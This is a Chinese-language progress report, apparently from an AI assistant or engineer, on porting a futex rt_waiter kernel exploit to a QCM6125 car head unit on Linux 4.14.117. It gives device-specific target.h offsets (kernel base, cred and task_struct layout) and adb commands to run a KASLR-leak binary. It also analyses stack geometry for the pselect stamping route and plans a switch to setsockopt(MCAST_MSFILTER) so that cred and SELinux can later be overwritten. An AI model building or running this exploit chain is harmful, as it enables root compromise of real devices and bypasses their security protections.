# P1 结果 / P2b 构建说明（trinket QCM6125 / 4.14.117）

## 1. 已完成

| 项 | 结果 |
|---|---|
| NDK | r29 (darwin-x86_64) 安装于 `ghostlock/ndk/android-ndk-r29` |
| 移植目录 | `ghostlock/port/exploit/`（OPPO 4.14.180 代码 + 我们的 target） |
| target | `targets/trinket-qcm6125/target.h`（按设备镜像逐项替换） |
| 新增入口 | `src/p2b_main.c`（只跑 KASLR leak，不做任何写操作） |
| 构建脚本 | `Makefile.p2b` |
| 产物 | `p2b_leak`，aarch64 PIE，`/system/bin/linker64`，API 29 |
| 大小 / 校验 | 103,776 B / `sha256 eac3aac5c655d6201331c5a692a92b03f74c9bf710c0bfd7aeb90f69bad4ecf8` |

target.h 替换的关键值（全部来自设备 boot.img 反汇编）：

```
KIMAGE_TEXT_BASE      0xffffff8008080000
P0_PAGE_OFFSET        0xffffffc000000000
P0_PHYS_OFFSET        0x40000000
P0_KERNEL_PHYS_LOAD   0x40080000
VMEMMAP_START         0xffffffbf00000000
SLIDE_LOGGERS_0_1     0xffffff800a212588
SLIDE_NFULNL_LOGGER   0xffffff800a212668
SLIDE_BOOT_ID         0xffffff800b618c30
TASK_CRED 0x818  TASK_PI_LOCK 0x8d4  TASK_PI_BLOCKED_ON 0x8f8
CRED_SIZE 0xa8   CRED_CAPS_OFF 0x30  (5 caps)
```

> 注意：`FAKE_WAITER_*`（skb payload 用的那组）仍是 OPPO 的 plist 布局，
> P2b 不经过主路线，暂不受影响；做主路线前必须改成 rb_node（task 0x30 / lock 0x38）。

## 2. P2b 怎么跑（等你确认后再执行）

```bash
adb push port/exploit/p2b_leak /data/local/tmp/p2b_leak
adb shell chmod 755 /data/local/tmp/p2b_leak
adb shell /data/local/tmp/p2b_leak
```

- 日志：`/data/local/tmp/p2b.log`（每条 `fsync`，panic 也能留）
- 退出码：0 = leak 合理；2 = leak 失败；3 = 值不合理
- 不会写 cred / SELinux / fops；但**失败可能 panic 重启**

## 3. ⚠️ 关键静态发现：pselect 路线在本 build 上几何不够

我把两条 syscall 路径的栈帧逐层算了出来（`_text` 反汇编，单位：相对 syscall 入口 SP 往下的偏移）：

| 路径 | 帧 | 关键偏移 |
|---|---|---|
| `sys_futex` (0x8176ab8) | `sub sp,#0x70` | 调用 `do_futex` |
| `do_futex` (0x8173520) | `sub sp,#0x1e0` | `add x0, sp, #0xc0` → **rt_waiter 在 0x70+0x1e0-0xc0 = 0x190** |
| `sys_pselect6` (0x8293b18) | `sub sp,#0xa0` | 调用 `core_sys_select` |
| `core_sys_select` (0x8292f98) | `sub sp,#0x1c0` | `add x21, sp, #0x50` → **stack_fds 在 0xa0+0x1c0-0x50 = 0x210** |

`stack_fds` 总长 256 B，但 nfds=320 时用户可控区只有 3×40 = **120 B**：

```
地址（低 → 高）      S0-0x210        S0-0x198  S0-0x190
                     |-- 用户可控 --|  res_*   |-- rt_waiter --|
                     <---- 120B ---->          <---- 0x50 ---->
```

- 需要 fake waiter 的 word 0 落在 `stack_fds + 0x80`（128 B）
- 可控上限是 word 14（120 B）
- 即 `PSELECT_WAITER_WORD_SHIFT` 需要 **16**，但最大只能到 **14**，且 16 已经完全出窗

**结论：OPPO 的 pselect 栈占位路线（SHIFT=2）在这颗 4.14.117 上结构上走不通。**
它可能适用于 OPPO 自己 4.14.180 的帧布局，但不适用于我们的 build。
这也解释了为什么 OPPO 仓库里 waiter 布局等几处明显对不上——它大概率没有在真机上验证过。

## 4. 所以 P2b 的预期

二进制能启动、能执行，但按上面的几何，race 命中后 fake waiter 落不到 stale waiter 上，
**大概率 panic 或直接失败**。它现在更适合作为“确认几何”的诊断器，而不是期望成功的工具。

## 5. 下一步建议（等你决定）

把 stamping syscall 从 `pselect` 换成能覆盖到 `S0-0x190..S0-0x140` 的路径。
候选是 Shield 用的 **multicast `IP_MSFILTER`**：缓冲区 264 B，只要它起始于
`S0-0x190` 到 `S0-0x248` 之间，就能完整覆盖 waiter（LSPrivilege 的
`multicast_waiter { waiter_off = 96, buffer_size = 264 }` 正是这个形状）。

需要做的事：

1. 反汇编 4.14.117 的 `sys_setsockopt → ip_setsockopt → do_ip_setsockopt →
   ip_mc_msfilter` 链，算出 264 B 缓冲相对入口 SP 的偏移
2. 若落在 `[0x190, 0x248]`，把 slide 的 stamping 换成 `setsockopt(MCAST_MSFILTER)`
3. 重新编译 P2b，先验证 leak

这一步仍然是静态分析，不需要动设备。

## 6. 风险

- 任何一次运行都可能 panic；设备是车机，重启有成本
- 不在行驶/关键场景测试；先确认 fastboot 可用
- 本次没有刷机、没有写分区，所有产物只在工作区和 `/data/local/tmp`
